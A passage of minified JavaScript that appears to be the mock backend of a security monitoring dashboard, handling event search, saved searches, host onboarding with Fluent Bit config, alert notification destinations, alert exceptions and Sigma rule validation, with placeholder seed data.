a=e.path.split(`/`).at(-1)?.replace(/\.yml$/,``)??``,o=so[e.name??``]??so[a];if(!o)return null;let s=o.reasons.map(e=>fo(e,r)).filter(e=>e!==null);return s.length===0?null:{type:`sigma`,eventId:r.id,reasons:s,exceptions:o.exceptions??!1}}var mo=864e5,ho={"5m":3e5,"1h":36e5,"1d":mo};function go(e){return btoa(e).replace(/\+/g,`-`).replace(/\//g,`_`).replace(/=+$/,``)}function _o(e){try{return atob(e.replace(/-/g,`+`).replace(/_/g,`/`))}catch{return}}function vo(e){let t=e.to?Date.parse(e.to):Date.now();return{from:e.from?Date.parse(e.from):t-mo,to:t}}function yo(e,t){let n=Date.parse(e);return n>=t.from&&n<=t.to}function bo(e,t,n,r){let i=0;if(n){let[r=``,a=``]=(_o(n)??``).split(`|`);i=e.findIndex(e=>t(e)<r||t(e)===r&&e.id<a),i===-1&&(i=e.length)}let a=e.slice(i,i+r),o=a[a.length-1];return{items:a,nextCursor:i+r<e.length&&o?go(`${t(o)}|${o.id}`):null}}var xo=e=>e.toLowerCase();function So(e,t){let n=vo(t),r=h(t.q??``);return e.events.filter(e=>yo(e.ts,n)&&(!t.source||e.source===t.source)&&(!t.host||xo(e.host)===xo(t.host))&&(!t.user||e.user===t.user)&&(!t.ip||e.srcIp===t.ip)&&(!t.action||e.action===t.action)&&(!t.outcome||e.outcome===t.outcome)&&(!r.ok||Za(r.search,e)))}function Co(e,t){return bo(So(e,t),e=>e.ts,t.cursor,t.limit)}function wo(e,t){let n=So(e,t);return{events:n.length,complete:!0,fields:t.fields.map(e=>{let r=new Map;for(let t of n){let n=Ja(t,e);n!==void 0&&r.set(n,(r.get(n)??0)+1)}let i=[...r].map(([e,t])=>({value:e,events:t}));return i.sort((e,t)=>t.events-e.events||(e.value<t.value?-1:1)),{field:e,events:i.reduce((e,t)=>e+t.events,0),different:i.length,values:i.slice(0,t.limit)}})}}function To(e,t){let n=So(e,t),r=Ao(n.map(e=>e.ts),vo(t),t);return{events:n.length,overTime:r}}function Eo(e,t){let n=vo(t);return yo(e.lastSeen,n)&&(!t.status||t.status.includes(e.status))&&(!t.level||t.level.includes(e.level))&&(!t.ruleId||e.ruleId===t.ruleId)&&(!t.technique||e.techniques.includes(t.technique))&&(!t.host||e.host!==null&&xo(e.host)===xo(t.host))&&(!t.ip||e.entities.ips.includes(t.ip))&&(!t.user||e.entities.users.includes(t.user))}function Do(e,t){return bo(e.alerts.filter(e=>Eo(e,t)),e=>e.lastSeen,t.cursor,t.limit)}function Oo(e,t){let n=e.alerts.find(e=>e.id===t);if(!n)return;let r=(e.alertEvents.get(t)??[]).map(t=>e.events.find(e=>e.id===t)).filter(e=>e!==void 0).slice(0,100),i=n.ruleType===`system`,a=i?null:e.rules.find(e=>e.id===n.ruleId)??null;return{alert:n,rule:a,monitor:i?$a(n.ruleId):null,events:r,why:a===null?null:po(a,e.rules,r),...qi(e,n),threats:Ni(n.entities.ips),inCase:ga(e,n.id)}}function ko(e,t){let n=t.q?xo(t.q):void 0,r=e.rules.filter(e=>(!n||[e.title,e.name??``,e.description??``,e.id,e.path].some(e=>xo(e).includes(n)))&&(!t.level||t.level.includes(e.level))&&(!t.technique||e.techniques.includes(t.technique))&&(!t.origin||e.origin===t.origin)&&(t.supported===void 0||e.supported===t.supported)&&(t.enabled===void 0||e.enabled===t.enabled)&&(t.waiting===void 0||yi(e)===t.waiting)).map(t=>({...t,matches:e.alerts.filter(e=>e.ruleId===t.id).length,waiting:yi(t)})),i=t.cursor?Number((_o(t.cursor)??``).replace(/^o:/,``)):0,a=Number.isInteger(i)&&i>0?i:0,o=r.slice(a,a+t.limit),s=a+o.length;return{items:o,nextCursor:s<r.length?go(`o:${s}`):null}}function Ao(e,t,n){let r=ho[n.bucket],i=n.utcOffset*6e4,a=new Map;for(let n of e){let e=Date.parse(n);if(e<t.from||e>t.to)continue;let o=Math.floor((e+i)/r)*r-i;a.set(o,(a.get(o)??0)+1)}return[...a.entries()].sort(([e],[t])=>e-t).map(([e,t])=>({t:new Date(e).toISOString(),count:t}))}function jo(e,t=10){let n=new Map;for(let t of e)t!==void 0&&n.set(t,(n.get(t)??0)+1);return[...n.entries()].sort((e,t)=>t[1]-e[1]||e[0].localeCompare(t[0])).slice(0,t)}function Mo(e,t){let n=vo(t),r=e.events.filter(e=>yo(e.ts,n)),i=e.alerts.filter(e=>yo(e.lastSeen,n)),o=Object.fromEntries(xe.map(e=>[e,i.filter(t=>t.level===e).length])),s=Object.fromEntries(a.map(e=>[e,i.filter(t=>t.status===e).length])),c=new Map(e.rules.map(e=>[e.id,e]));return{events:r.length,alerts:{total:i.length,byLevel:o,byStatus:s},eventsOverTime:Ao(r.map(e=>e.ts),n,t),alertsOverTime:Ao(i.map(e=>e.lastSeen),n,t),topSourceIps:jo(r.map(e=>e.srcIp)).map(([e,t])=>({ip:e,count:t})),topUsers:jo(r.map(e=>e.user)).map(([e,t])=>({user:e,count:t})),topRules:jo(i.map(e=>e.ruleId)).map(([e,t])=>{let n=c.get(e);return{ruleId:e,title:n?.title??e,level:n?.level??`informational`,count:t}})}}function No(e,t){let n=vo(t),r=new Map,i=new Map;for(let t of e.rules)if(t.supported&&t.enabled)for(let e of t.techniques)r.set(e,(r.get(e)??0)+1),yi(t)&&i.set(e,(i.get(e)??0)+1);let a=new Map;for(let t of e.alerts)if(yo(t.lastSeen,n))for(let e of t.techniques)a.set(e,(a.get(e)??0)+1);let o=e=>({id:e.id,name:e.name,url:e.url,rules:r.get(e.id)??0,waiting:i.get(e.id)??0,alerts:a.get(e.id)??0});return{tactics:e.attack.tactics.map(t=>{let n=e.attack.techniques.filter(e=>e.tactics.includes(t.shortname)),i=n.filter(e=>!e.subtechnique).sort((e,t)=>e.name.localeCompare(t.name)).flatMap(e=>[o(e),...n.filter(t=>t.subtechnique&&t.id.startsWith(`${e.id}.`)).filter(e=>r.has(e.id)||a.has(e.id)).sort((e,t)=>e.id.localeCompare(t.id)).map(o)]);return{id:t.id,shortname:t.shortname,name:t.name,techniques:i}})}}var Po=36e5,Fo=e=>`01930f6e-8a4b-7c2d-9e1f-5ea4c${e.toString(16).padStart(7,`0`)}`,Io=[{id:Fo(1),name:`Failed sign-ins`,q:`action:ssh_login outcome:failure`,createdBy:A,createdAt:new Date(Date.now()-50*Po).toISOString()},{id:Fo(2),name:`Web errors without the health check`,q:`sc-status>=500 not "GET /health"`,createdBy:A,createdAt:new Date(Date.now()-3*Po).toISOString()}],Lo=10;function Ro(e){let t=h(e??``);if(t.ok)return;let{code:n,position:r}=t.error;return E(400,`Bad Request`,`Invalid query`,[{path:`q`,message:`${ue[n]} (character ${r+1})`}])}function zo(e){let t=(t,n,r)=>y.get(t,({request:t})=>{let i=n.safeParse(O(t));return i.success?Ro(i.data.q)??r(e(),i.data):D(i.error)});return[t(`/api/events`,m,(e,t)=>b.json(Co(e,t))),t(`/api/events/values`,le,(e,t)=>b.json(wo(e,t))),t(`/api/events/histogram`,Ke,(e,t)=>b.json(To(e,t))),t(`/api/events/export`,n,(e,t)=>{let{items:n}=Co(e,{...t,limit:200});return new b(n.map(e=>`${JSON.stringify(e)}\n`).join(``),{headers:{"Content-Type":`application/x-ndjson; charset=utf-8`,"Content-Disposition":`attachment; filename="events.ndjson"`}})}),y.get(`/api/events/:id`,({params:t})=>{let n=v.safeParse(t);if(!n.success)return D(n.error);let r=e().events.find(e=>e.id===n.data.id);return r?b.json(r):E(404,`Not Found`,`No such event.`)}),y.get(`/api/searches`,()=>b.json({items:[...Io].sort((e,t)=>e.name.toLowerCase()<t.name.toLowerCase()?-1:1)})),y.post(`/api/searches`,async({request:e})=>{let t=be.safeParse(await k(e));if(!t.success)return D(t.error);let n=Ro(t.data.q);if(n)return n;let{name:r,q:i}=t.data;if(Io.some(e=>e.name.toLowerCase()===r.toLowerCase()))return E(409,`Conflict`,`A saved search with this name exists`);Lo+=1;let a={id:Fo(Lo),name:r,q:i,createdBy:P(),createdAt:new Date().toISOString()};return Io=[...Io,a],R({actor:P(),action:`search.save`,target:a.id,details:{name:r,q:i}}),b.json(a,{status:201})}),y.delete(`/api/searches/:id`,({params:e})=>{let t=v.safeParse(e);if(!t.success)return D(t.error);let n=Io.find(({id:e})=>e===t.data.id);return n?(Io=Io.filter(({id:e})=>e!==n.id),R({actor:P(),action:`search.delete`,target:n.id,details:{name:n.name,q:n.q}}),new b(null,{status:204})):E(404,`Not Found`,`Saved search not found`)})]}var Bo=6e4;function Vo(e){return{sources:[],firstSeenAt:null,lastSeenAt:null,lastEventAt:null,lagSeconds:null,eventsLast24h:0,linesRejected:0,silentAfterSeconds:ce,note:null,declared:!1,status:`ok`,...e}}function Ho(e=Date.now()){let t=t=>new Date(e-t*Bo).toISOString();return[Vo({name:`bastion-01`,sources:[`linux_auth`],firstSeenAt:t(12960),lastSeenAt:t(1),lastEventAt:t(1.05),lagSeconds:3,eventsLast24h:1210}),Vo({name:fr,sources:[`linux_auth`],firstSeenAt:t(43200),lastSeenAt:t(pr),lastEventAt:t(pr+1),lagSeconds:60,declared:!0,note:jr(`Standby database`,T.script),status:`silent`}),Vo({name:`laptop-07`,sources:[`windows_event`],firstSeenAt:t(28800),lastSeenAt:t(4320),lastEventAt:t(4322),lagSeconds:120,silentAfterSeconds:null,declared:!0,note:`Comes and goes`}),Vo({name:`new-host-01`,declared:!0,status:`waiting`}),Vo({name:`web-01`,sources:[`linux_auth`,`nginx_access`],firstSeenAt:t(12960),lastSeenAt:t(2),lastEventAt:t(2.2),lagSeconds:12,eventsLast24h:8450,silentAfterSeconds:3600,declared:!0}),Vo({name:`WS-0187`,sources:[`windows_event`],firstSeenAt:t(8640),lastSeenAt:t(6),lastEventAt:t(6.5),lagSeconds:30,eventsLast24h:412,linesRejected:3})]}var Uo=Ho();function Wo(){return Uo}function Go(e,t,n){return b.json({type:`about:blank`,title:t,status:e,detail:n},{status:e,headers:{"Content-Type":`application/problem+json`}})}async function Ko(e){try{return await e.json()}catch{return}}function qo(e,t){let n=he(t);return[`# Fluent Bit configuration for ${e.host.name}, made by Centinela (mock).`,`#    ${n.protect}`,`pipeline:`,`  outputs:`,...e.token.sources.map(t=>[`    - name: http`,`      uri: "/api/ingest?source=${t}&host=${e.host.name}&ack=stored"`,`      header: "Authorization Bearer ${e.secret}"`].join(`
`)),``].join(`
`)}function Jo(){return[y.get(`/api/hosts`,()=>N()?b.json({items:[...Uo].sort((e,t)=>e.name.localeCompare(t.name))}):Go(401,`Unauthorized`,`Sign in to continue`)),y.patch(`/api/hosts/:name`,async({params:e,request:t})=>{if(!N())return Go(401,`Unauthorized`,`Sign in to continue`);let n=ne.safeParse(e.name),r=ve.safeParse(await Ko(t));if(!n.success||!r.success)return Go(400,`Bad Request`,`Invalid body`);let i=Uo.find(e=>e.name===n.data);return i?(r.data.silentAfterSeconds!==void 0&&(i.silentAfterSeconds=r.data.silentAfterSeconds),r.data.note!==void 0&&(i.note=r.data.note),i.declared=!0,R({actor:P(),action:`host.update`,target:i.name,details:{...r.data}}),b.json(i)):Go(404,`Not Found`,`Host not found`)}),y.post(`/api/hosts`,async({request:e})=>{if(!N())return Go(401,`Unauthorized`,`Sign in to continue`);let t=xt.safeParse(await Ko(e));if(!t.success)return Go(400,`Bad Request`,`Invalid body`);let{name:n,system:r,sources:i}=t.data,a=Uo.find(e=>e.name===n);a||(a=Vo({name:n,declared:!0,status:`waiting`}),Uo.push(a));let{token:o,secret:s}=ci({label:`host ${n}`.slice(0,100),sources:i,hosts:[n.replace(/[A-Z]+/g,e=>e.toLowerCase())]});R({actor:P(),action:`host.create`,target:n,details:{system:r,sources:i,token:o.id}});let c={host:a,token:o,secret:s},l={...c,config:{filename:`fluent-bit.yaml`,text:qo(c,r)}};return b.json(l,{status:201})})]}var Yo=6e4,X=60*Yo,Xo=24*X,Zo=`whsec_${`bW9jaw`.repeat(7)}bQ==`,Qo=e=>`01930f6e-8a4b-7c2d-9e1f-de57${e.toString(16).padStart(8,`0`)}`,$o={level:`high`,hours:null,cases:!1,summaryAt:null,summaryOf:`day`,timeZone:`America/Lima`},es={enabled:!0,language:`es`,dashboardUrl:`https://ambar.example.org`,waiting:0,lastSentAt:null,failingSince:null,error:null,nextAttemptAt:null};function ts(e=Date.now()){let t=t=>new Date(e-t).toISOString(),n={createdAt:t(30*Xo),updatedAt:t(30*Xo)},r=(e,n,r)=>({id:Qo(e),title:n,createdAt:t(r+1e4),sentAt:t(r)}),i=[{...es,...n,id:Qo(1),kind:`slack`,name:`Security channel`,settings:{},host:`hooks.slack.com`,rules:{...$o,cases:!0},lastSentAt:t(12*Yo)},{...es,...n,id:Qo(2),kind:`telegram`,name:`On call`,settings:{chatId:`-1001234567890`},host:`api.telegram.org`,rules:{...$o,level:`critical`},lastSentAt:t(9*X)},{...es,...n,id:Qo(3),kind:`email`,name:`IT manager`,settings:{host:`smtp.example.org`,port:587,security:`starttls`,username:`ambar@example.org`,from:`ambar@example.org`,to:[`it.manager@example.org`]},host:`smtp.example.org`,rules:{...$o,level:null,summaryAt:`08:00`},lastSentAt:t(6*X)},{...es,...n,id:Qo(4),kind:`webhook`,name:`Tickets`,settings:{},host:`tickets.example.org`,rules:{...$o,level:`medium`,hours:{days:[1,2,3,4,5],from:`09:00`,to:`18:00`,outside:`critical`}},waiting:3,lastSentAt:t(2*X),failingSince:t(50*Yo),error:{code:`failing`,status:503,at:t(4*Yo)},nextAttemptAt:t(-16*Yo)}],[a,o,s,c]=i.map(({id:e})=>e);return{destinations:i,messages:[[a??``,[r(11,`Alerta alta en web-02`,12*Yo),r(12,`admin dejó a ana.torres a cargo del caso 2`,3*X),r(13,`5 alertas nuevas, 1 de ellas crítica`,9*X)]],[o??``,[r(21,`Alerta crítica en bastion-01`,9*X)]],[s??``,[r(31,`Las últimas 24 horas`,6*X)]],[c??``,[{...r(41,`2 alertas nuevas`,50*Yo),sentAt:null},r(42,`Alerta media en web-01`,2*X)]]]}}var ns,rs=0,is=1e3;function Z(){if(ns===void 0){let{destinations:e,messages:t}=ts();ns={destinations:e,messages:new Map(t)}}return ns}var as=()=>Z().destinations,os=(e,t,n)=>R({actor:P(),action:e,target:t,details:n}),ss=e=>E(409,`Conflict`,`The destination cannot be so`,[{path:e,message:e}]),cs=(e,t)=>Z().destinations.some(n=>n.id!==t&&n.name.toLowerCase()===e.toLowerCase());function ls(e){let t=v.safeParse(e);return t.success?Z().destinations.find(({id:e})=>e===t.data.id)??E(404,`Not Found`,`Destination not found`):D(t.error)}function us(e){let{destinations:t}=Z(),n=t.filter(({id:t})=>t!==e.id);Z().destinations=[...n,e].toSorted((e,t)=>e.name.localeCompare(t.name))}var ds=(e,t,n)=>`host`in t?String(t.host):e===`telegram`?`api.telegram.org`:`url`in n?new URL(String(n.url)).host:``;function fs(){return[y.get(`/api/destinations`,()=>N()?b.json({items:Z().destinations,unreadable:rs}):E(401,`Unauthorized`,`Sign in to continue`)),y.post(`/api/destinations`,async({request:e})=>{let t=g.safeParse(await k(e));if(!t.success)return D(t.error);let{credentials:n,...r}=t.data;if(Z().destinations.length>=20)return ss(`too-many`);if(cs(r.name))return ss(`name-taken`);is+=1;let i=new Date().toISOString(),a={...es,...r,id:Qo(is),host:ds(r.kind,r.settings,n),createdAt:i,updatedAt:i};us(a),os(`destination.create`,a.id,{kind:r.kind,name:r.name});let o=r.kind===`webhook`?Zo:null;return b.json({destination:a,signingSecret:o},{status:201})}),y.patch(`/api/destinations/:id`,async({params:e,request:t})=>{let n=ls(e);if(n instanceof b)return n;let r=Ce.safeParse(await k(t));if(!r.success)return D(r.error);let{credentials:i,...a}=r.data;if(a.kind!==n.kind)return ss(`other-kind`);if(a.name!==void 0&&cs(a.name,n.id))return ss(`name-taken`);let o=a.settings??n.settings,s={...n,...Object.fromEntries(Object.entries(a).filter(([,e])=>e!==void 0)),settings:o,host:ds(n.kind,o,i??{})||n.host,failingSince:null,error:null,nextAttemptAt:null,updatedAt:new Date().toISOString()};return us(s.enabled?s:{...s,waiting:0}),os(`destination.update`,n.id,{kind:n.kind,name:s.name}),b.json({destination:s,signingSecret:null})}),y.delete(`/api/destinations/:id`,({params:e})=>{let t=ls(e);return t instanceof b?t:(Z().destinations=Z().destinations.filter(({id:e})=>e!==t.id),os(`destination.delete`,t.id,{kind:t.kind,name:t.name}),new b(null,{status:204}))}),y.post(`/api/destinations/:id/test`,({params:e})=>{let t=ls(e);if(t instanceof b)return t;let n=t.error;return os(`destination.test`,t.id,{name:t.name,ok:n===null}),b.json({ok:n===null,error:n})}),y.get(`/api/destinations/:id/messages`,({params:e})=>{let t=ls(e);if(t instanceof b)return t;let n=Z().messages.get(t.id)??[];return b.json({items:n})})]}var ps=6e4,ms=1440*ps,hs=1e9,gs={free:171*hs,total:250*hs,daysLeft:null},_s=null,vs=gs;function ys(){let e=Wo().filter(({status:e})=>e===`silent`).length,t=za().filter(({status:e})=>e===`failing`),n=as().filter(e=>e.enabled&&e.failingSince!==null);return[...e>0?[{code:`hosts_silent`,hosts:e}]:[],...t.length>0?[{code:`connectors_failing`,names:t.map(({name:e})=>e)}]:[],...n.length>0?[{code:`notices_stuck`,names:n.map(({name:e})=>e)}]:[]]}function bs(e){return Array.from({length:30},(t,n)=>{let r=29-n;return{day:new Date(e-r*ms).toISOString().slice(0,10),bytes:Math.round((4.9-r*.094+.02*Math.sin(n))*hs)}})}function xs(e){let t=Date.now(),n=10*ps,r=t-1440*ps,i=new Map;for(let{ts:a}of e.events){let e=Date.parse(a);if(e<=r||e>t)continue;let o=Math.floor(e/n)*n;i.set(o,(i.get(o)??0)+1)}let a=[...i.values()].reduce((e,t)=>e+t,0);return{at:new Date(t).toISOString(),version:`0.3.0`,startedAt:new Date(t-12*ms-300*ps).toISOString(),problems:[..._s??ys()],ingest:{perMinute:a/1440,events:a,rejected:3,lastAt:new Date(t-ps).toISOString()},detection:{rules:e.rules.filter(({enabled:e})=>e).length,delayMs:14200,windowMs:1e4,busy:.03,waiting:4},database:{bytes:4.9*hs,perDay:94e6,keepDays:90,keepBytes:null},disk:vs,memory:312e6,hours:[...i].sort(([e],[t])=>e-t).map(([e,t],n)=>({at:new Date(e).toISOString(),events:t,delayMs:11e3+n*1700%4300})),days:bs(t)}}function Ss(e){return[y.get(`/api/status`,()=>b.json(xs(e())))]}var Cs=864e5,Q=e=>new Date(Date.now()+e*Cs).toISOString(),ws=e=>`01a1c0de-0000-7000-8000-${e.toString(16).padStart(12,`0`)}`,Ts=`0f6a3c1e-7b1d-4c2e-9a10-5d2e3f4a5b04`,Es,Ds=10,Os=()=>[{id:ws(1),ruleId:null,ruleTitle:null,conditions:[{field:`source.ip`,kind:`network`,values:[`10.20.0.0/28`]}],reason:`Escáner de vulnerabilidades de la oficina: corre cada lunes.`,createdBy:A,createdAt:Q(-27),until:Q(3),state:`active`,endedBy:null,endedAt:null,leftOut:1204,lastLeftOut:Q(-.2)},{id:ws(2),ruleId:Ts,ruleTitle:null,conditions:[{field:`user.name`,kind:`is`,values:[`practicante`]},{field:`sudo.command`,kind:`starts`,values:[`/usr/bin/apt `]}],reason:`Prácticas de administración de sistemas, hasta que acabe el ciclo.`,createdBy:A,createdAt:Q(-10),until:Q(80),state:`active`,endedBy:null,endedAt:null,leftOut:0,lastLeftOut:null},{id:ws(3),ruleId:Ts,ruleTitle:null,conditions:[{field:`host.name`,kind:`is`,values:[`db-01`,`db-02`]}],reason:jr(`Mudanza de las bases de datos.`,T.img),createdBy:`ana`,createdAt:Q(-60),until:Q(30),state:`ended`,endedBy:A,endedAt:Q(-20),leftOut:1,lastLeftOut:Q(-21)}],ks=()=>Es??=Os(),As=e=>e.split(`.`).reduce((e,t)=>e*256+Number(t),0);function js(e,t){let[n=``,r=`32`]=t.split(`/`),i=2**(32-Number(r));return Math.floor(As(e)/i)===Math.floor(As(n)/i)}function Ms({field:e,kind:t,values:n},r){let i=r.get(e.toLowerCase());return i!==void 0&&n.some(e=>{let n=e.toLowerCase();switch(t){case`is`:return i===n;case`starts`:return i.startsWith(n);case`ends`:return i.endsWith(n);case`contains`:return i.includes(n);case`network`:return js(i,n)}})}function Ns(e,t){if(t.ruleType===`correlation`){let e=(t.groupKey??``).split(`,`).map(e=>e.split(`=`));return[new Map(e.map(([e=``,t=``])=>[e,t.toLowerCase()]))]}let n=new Set(e.alertEvents.get(t.id));return e.events.filter(e=>n.has(e.id)).map(({fields:e,host:t,user:n,srcIp:r})=>new Map(Object.entries({"host.name":t,"user.name":n,"source.ip":r,...e}).map(([e,t])=>[e.toLowerCase(),String(t).toLowerCase()])))}function Ps(e,t,n){let r=e.alerts.filter(e=>e.ruleType!==`system`&&(t===null||e.ruleId===t)&&e.lastSeen>=Q(-30)),i=r.filter(t=>{let r=Ns(e,t);return r.length>0&&r.every(e=>n.every(t=>Ms(t,e)))}),a=i.filter(e=>e.status!==`closed`);return{reach:{alerts:r.length,looked:r.length,covered:i.length,open:a.length},open:a}}function Fs(e,t){let n=new Map;for(let r of e)n.set(t(r),[...n.get(t(r))??[],r]);return n}function Is(e,t){let n=e.alerts.filter(e=>e.ruleType!==`system`&&e.lastSeen>=Q(-t)),r=[...Fs(n,e=>e.ruleId)].filter(([,e])=>e.length>1).map(([t,n])=>{let r=e.rules.find(e=>e.id===t),i=ks().filter(e=>e.ruleId===t&&e.state===`active`),a=[`host`,`user`,`ip`].flatMap(e=>{let[t]=[...Fs(n.flatMap(t=>t.entities[`${e}s`]),e=>e)].map(([e,t])=>[e,t.length]).sort((e,t)=>t[1]-e[1]);return t&&t[1]*2>n.length?[{what:e,value:t[0],alerts:t[1]}]:[]}),o=n.filter(e=>e.status===`closed`);return{id:t,title:n[0]?.ruleTitle??``,type:n[0]?.ruleType===`correlation`?`correlation`:`sigma`,level:r?.level??null,enabled:r?.enabled??!1,alerts:n.length,matches:n.reduce((e,t)=>e+t.count,0),closed:o.length,harmless:o.filter(e=>e.resolution!==`true_positive`).length,often:a.sort((e,t)=>t.alerts-e.alerts),exceptions:i.length,leftOut:i.reduce((e,t)=>e+t.leftOut,0)}});return r.sort((e,t)=>t.alerts-e.alerts||t.matches-e.matches||(e.id<t.id?-1:1)),{days:t,from:Q(-t),alerts:n.length,rules:r.slice(0,10)}}function Ls(e){let t=t=>e().rules.find(e=>e.id===t)?.title??null,n=e=>({...e,ruleTitle:t(e.ruleId)}),r=e=>{let t=v.safeParse(e);return ks().find(e=>e.id===t.data?.id)},i=()=>E(404,`Not Found`,`Exception not found`);return[y.get(`/api/exceptions`,({request:e})=>{let t=u.safeParse(O(e));if(!t.success)return D(t.error);let{ruleId:r,state:i}=t.data,a=ks().filter(e=>e.state===`active`==(i===`active`)).filter(e=>r===void 0||e.ruleId===null||e.ruleId===r).sort((e,t)=>e.until<t.until?-1:1);return b.json({items:a.map(n)})}),y.post(`/api/exceptions/reach`,async({request:t})=>{let n=ht.safeParse(await k(t));return n.success?b.json(Ps(e(),n.data.ruleId,n.data.conditions).reach):D(n.error)}),y.post(`/api/exceptions`,async({request:r})=>{let i=Ne.safeParse(await k(r));if(!i.success)return D(i.error);let{ruleId:a,conditions:o,reason:s,days:c,closeOpen:l}=i.data,u=l?Ps(e(),a,o).open:[];for(let e of u)e.status=`closed`,e.resolution=`false_positive`,e.note??=s;let d={id:ws(Ds+=1),ruleId:a,ruleTitle:null,conditions:o,reason:s,createdBy:P(),createdAt:Q(0),until:Q(c),state:`active`,endedBy:null,endedAt:null,leftOut:0,lastLeftOut:null};return ks().push(d),R({actor:P(),action:`exception.create`,target:d.id,details:{rule:t(a),reason:s,until:d.until}}),b.json({exception:n(d),closed:u.length},{status:201})}),y.patch(`/api/exceptions/:id`,async({params:e,request:t})=>{let a=s.safeParse(await k(t));if(!a.success)return D(a.error);let o=r(e);return o?o.state===`ended`?E(409,`Conflict`,`This exception was ended`):(o.reason=a.data.reason??o.reason,a.data.days!==void 0&&(o.until=Q(a.data.days),o.state=`active`),b.json(n(o))):i()}),y.post(`/api/exceptions/:id/end`,({params:e})=>{let t=r(e);return t?(t.state!==`ended`&&(t.state=`ended`,t.endedBy=P(),t.endedAt=Q(0)),b.json(n(t))):i()}),y.get(`/api/noise`,({request:t})=>{let n=fe.safeParse(O(t));return n.success?b.json(Is(e(),n.data.days)):D(n.error)})]}var Rs=new Map;function zs(e){let t=Rs.get(e),[n]=t??[],r=t?.at(-1);return n===void 0||r===void 0||n.source===null?null:{version:n.version,createdBy:r.writtenBy,createdAt:r.writtenAt,changedBy:n.writtenBy,changedAt:n.writtenAt}}var Bs=/^([a-z_-]+):\s*(.*)$/i,Vs=new Set([`title`,`id`,`name`,`related`,`status`,`description`,`references`,`author`,`date`,`modified`,`tags`,`logsource`,`detection`,`correlation`,`falsepositives`,`level`,`license`]),Hs=e=>e.trim().replace(/^(['"])(.*)\1$/,`$2`);function Us(e){let t={tops:new Map,under:new Map,selections:new Map,condition:null},n=``;for(let[r,i]of e.split(`
`).entries()){let e=r+1;if(/^\s*(#.*)?$/.test(i))continue;let[,a,o=``]=Bs.exec(i)??[];a===void 0?t.under.set(n,[...t.under.get(n)??[],{text:i,line:e}]):(n=a,t.tops.set(a,{value:Hs(o),line:e}))}let r=[];for(let{text:e,line:n}of t.under.get(`detection`)??[]){let[,i=``,a=``]=/^\s*([^:]+?):(?:\s+(.*))?$/.exec(e)??[];/^\s*- /.test(e)?r.at(-1)?.values.push(Hs(e.replace(/^\s*- /,``))):i===`condition`?t.condition={text:a,line:n}:/^\s{4}\S/.test(e)?t.selections.set(i,r=[]):r.push({key:i,values:a===``?[]:[Hs(a)]})}return t}var Ws=e=>e.split(/[\s()]+/).filter(e=>!/^(and|or|not|of|them|all|\d*)$/i.test(e));function Gs(e,t,n){let r=[],i=(e,t,n={})=>r.push({severity:e,code:t,detail:null,suggestion:null,line:null,...n}),{tops:a,selections:o,condition:s}=e;for(let[e,{line:t}]of a)Vs.has(e)||i(`warning`,`key`,{detail:e,line:t});let c=a.has(`correlation`),l=c?[]:[`logsource`,`detection`];for(let t of[`title`,`id`,...l,`level`]){let n=a.get(t);(n===void 0||n.value===``&&!e.under.has(t))&&i(`error`,`missing`,{detail:t,line:n?.line??null})}let u=a.get(`level`);if(u?.value&&!oe.safeParse(u.value).success){let e=xe.find(e=>e[0]===u.value[0])??null;i(`error`,`level`,{detail:u.value,suggestion:e,line:u.line})}let d=a.get(`id`);if(d?.value){let{value:e,line:r}=d,a=n.find(n=>n.id===e&&n.id!==t);t!==void 0&&e!==t?i(`error`,`id-changed`,{detail:t,line:r}):a&&i(`error`,`id-taken`,{detail:a.title,line:r})}if(!c&&a.has(`detection`)){s===null&&i(`error`,`missing`,{detail:`condition`});for(let e of Ws(s?.text??``))e.includes(`*`)||o.has(e)||i(`error`,`condition-name`,{detail:e,line:s?.line??null})}return r.sort((e,t)=>(e.line??1/0)-(t.line??1/0))}function Ks(e,{attack:t}){let n=t=>e.tops.get(t)?.value||null,r=t=>(e.under.get(t)??[]).map(({text:e})=>Hs(e.replace(/^\s*- /,``))),i=Object.fromEntries((e.under.get(`logsource`)??[]).map(({text:e})=>e.split(`:`).map(e=>e.trim()))),a=ae(r(`tags`)),o=n(`id`)??``,s=r(`references`).find(e=>e.startsWith(`https://github.com/SigmaHQ/`));return{id:o,name:n(`name`),title:n(`title`)??``,description:n(`description`),type:e.tops.has(`correlation`)?`correlation`:`sigma`,level:oe.catch(`medium`).parse(n(`level`)),status:`experimental`,author:n(`author`),references:r(`references`),date:n(`date`),modified:n(`modified`),tags:r(`tags`),techniques:a,tactics:t.tacticsFor(a),logsource:e.tops.has(`correlation`)?null:i,falsepositives:r(`falsepositives`),origin:`own`,path:`rules/own/${o}.yml`,url:s??null,license:s===void 0?null:`DRL-1.1`,supported:!0,unsupportedReason:null,buildingBlock:!1,enabled:!1}}var qs=(e,t)=>t.logsources.some(t=>[`product`,`category`,`service`].every(n=>e.logsource?.[n]===void 0||e.logsource[n]===t[n]));function Js(e,t,n){let r=Us(t),i=Gs(r,n,e.rules),a=Ks(r,e),o=e.events.filter(e=>qs(a,e)).slice(0,50),s=new Set(o.flatMap(({fields:e})=>Object.keys(e))),c=yi(a)||a.type===`sigma`&&o.length===0,l=(r.under.get(`correlation`)??[]).map(({text:e})=>Hs(e.replace(/^\s*- /,``))),{product:u}=a.logsource??{},d=u===`windows`?`windows_sysmon`:`linux_logs`;return{problems:i,rule:i.some(({severity:e})=>e===`error`)?null:a,logs:a.type===`sigma`?{arrive:!c,feeds:c?[d]:[]}:null,silences:e.rules.filter(e=>l.includes(e.id)||e.name&&l.includes(e.name)).map(({id:e,title:t})=>({id:e,title:t})),fields:[...s].sort()}}function Ys(e,{key:t,values:n}){let r=e.toLowerCase();return n.some(e=>{let n=e.toLowerCase();return t.includes(`|contains`)?r.includes(n):t.includes(`|startswith`)?r.startsWith(n):t.includes(`|endswith`)?r.endsWith(n):r===n})}function Xs(e,t,n){let r=new Map(Object.entries(n.fields).map(([e,t])=>[e.toLowerCase(),String(t)])),i=[...e.selections].map(([t,n])=>{let i=n.map(e=>{let t=r.get((e.key.split(`|`)[0]??``).toLowerCase())??null;return{key:e.key,matched:t!==null&&Ys(t,e),said:t}}),a=RegExp(`\\bnot\\s+(\\d+ of )?${t}\\b`).test(e.condition?.text??``);return{name:t,matched:i.every(({matched:e})=>e),leavesOut:a,items:i}}),a=!qs(t,n);return{event:n,matched:!a&&i.every(e=>e.matched!==e.leavesOut),otherLogs:a,parts:a?[]:i}}function Zs(e,t,n){let 